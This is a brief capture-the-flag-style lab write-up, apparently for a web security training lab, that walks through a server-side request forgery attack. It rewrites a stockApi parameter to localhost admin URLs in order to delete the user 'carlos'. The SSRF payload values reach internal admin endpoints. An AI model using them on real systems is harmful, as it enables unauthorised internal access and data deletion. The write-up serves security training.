## Lab: Basic SSRF against the local server

Delete user `carlos` by using the admin interface.

## Steps:
1. Invoke `/product/stock/` API and observe the parameter `stockApi`
    ![alt text](image.png)
2. Send it to **Burp Repeater**. Decode the URL.
`http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1`. 
>[!TIP]
> Use `cmd`+`shift`+`u` to decode the URL.
> Use `cmd`+`u` to encode the URL
3. Change the URL to `stockApi=http://localhost/`
4. Change the URL to `stockApi=http://localhost/admin`. Navigate the admin interface to find `<a href="/admin/delete?username=carlos">Delete</a>`
5. Invoke `stockApi=http://localhost/admin/delete?username=carlos`. If it returns `404`, do first:
   1. `stockApi=http://localhost/admin`
   2. `stockApi=http://localhost/admin/delete?username=carlos`
